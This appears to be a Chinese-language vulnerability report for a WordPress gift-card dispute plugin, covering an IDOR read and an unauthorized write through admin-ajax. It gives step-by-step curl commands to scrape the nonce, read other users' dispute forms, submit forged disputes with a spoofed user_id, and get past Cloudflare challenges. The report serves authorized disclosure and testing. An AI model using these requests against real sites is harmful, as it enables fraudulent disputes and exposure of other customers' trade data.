# WordPress admin-ajax get_dispute_form / submit_front_end_dispute 越权读写纠纷（IDOR + 越权写）

## 前置条件
- 任意已注册并登录的低权限账号即可（subscriber 角色已足够；本例为前期注册的普通测试账号，WP userId=11774）。
- 页面公开下发 AJAX nonce：带登录 Cookie GET 业务页（如 /sell-gift-cards-crypto/），内联脚本含
  `var frontEndAjax = {"ajaxurl":"https://<TARGET>/wp-admin/admin-ajax.php","nonce":"<nonce>"}`。
- 目标注册了 admin-ajax actions：`get_dispute_form`、`submit_front_end_dispute`（礼品卡纠纷模块）。
- 服务端对这两个 action 不校验 submission/trade 归属，也不校验 trade 是否存在；user_id 完全信任客户端。

## 复现步骤
1) 登录拿会话：
```bash
curl -c jar.txt -s -o /dev/null -w '%{http_code}\n' -X POST 'https://<TARGET>/wp-login.php' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'log=<user>&pwd=<REDACTED>&wp-submit=Log+In&redirect_to=https%3A%2F%2F<TARGET>%2Fwp-admin%2F&testcookie=1'
```
判据：302 + Set-Cookie: wordpress_logged_in_* / wordpress_sec_*。

2) 取公开 nonce（无需任何特权）：
```bash
curl -b jar.txt -s 'https://<TARGET>/sell-gift-cards-crypto/' | grep -o 'frontEndAjax[^<]*'
```

3) IDOR 读：任意 submission_id 的纠纷表单：
```bash
curl -b jar.txt -s 'https://<TARGET>/wp-admin/admin-ajax.php' \
  --data 'action=get_dispute_form&submission_id=<他人ID>&nonce=<nonce>'
```
判据：HTTP 200 `{"success":true,"data":"...Trade ID: #46561 ... Brand: Walmart ... Amount: $100 ... dispute_nonce=6d3a8d74e6..."}`。
对照：submission_id=99999999（不存在）同样 success → 无存在性校验。表单内含品牌/面额与内部 dispute_nonce。

4) 越权写：不存在的 trade_id + 伪造 user_id + 假视频仍被接受：
```bash
curl -b jar.txt -s 'https://<TARGET>/wp-admin/admin-ajax.php' \
  -F 'action=submit_front_end_dispute' -F 'nonce=<nonce>' \
  -F 'trade_id=99999999' -F 'submission_id=99999999' -F 'user_id=1' \
  -F 'explanation=...' -F 'video_proof=@dummy.mp4;type=video/mp4'
```
判据：HTTP 200 `{"success":true,"data":{"message":"Dispute submitted successfully","redirect":"https://<TARGET>/submitted-dispute/"}}`。
写入生效旁证：站内/邮件收到 noreply@<TARGET> 「Your Trade Dispute #<编号> Has Been Submitted」（本例 Dispute #450422；12 字节伪造 mp4 通过上传校验）。

## 判定成立的标准
- 登录用户 A 可读任意 submission_id 的表单（IDOR 读）；
- 提交纠纷时 trade 归属/存在性均不校验、user_id 客户端可控（越权写）→ 理论上可对他人真实订单制造纠纷/退款请求。

## 边界与诚实声明
- 「无存在性校验」已实测排除（trade_id=99999999 提交成功并触发通知）；
- 「无归属校验」因无阳性对照（不能对真实他人订单提交）未单独排除——若对真实他人 trade_id 提交时服务端返回归属错误，则越权写降级为仅"脏数据写入"，需按此口径上报。

## 失败时的常见原因
- 返回 `-1` / `0`：nonce 过期或未带 Cookie。nonce 绑定用户与生命周期，重新 GET 业务页取最新值。
- action 不存在（400/0）：不同主题/插件 action 名不同，先读前端 JS 里实际注册的 admin-ajax 调用。
- video_proof 被拒：个别部署校验 MIME/大小/扩展名；本例 12 字节假 mp4 通过，按报错调整即可。
- Cloudflare 质询页：带完整浏览器头或降低速率。

## 注意
- 越权写会在真实业务落库并触发邮件通知，仅在授权范围内执行；explanation 字段写明授权测试说明。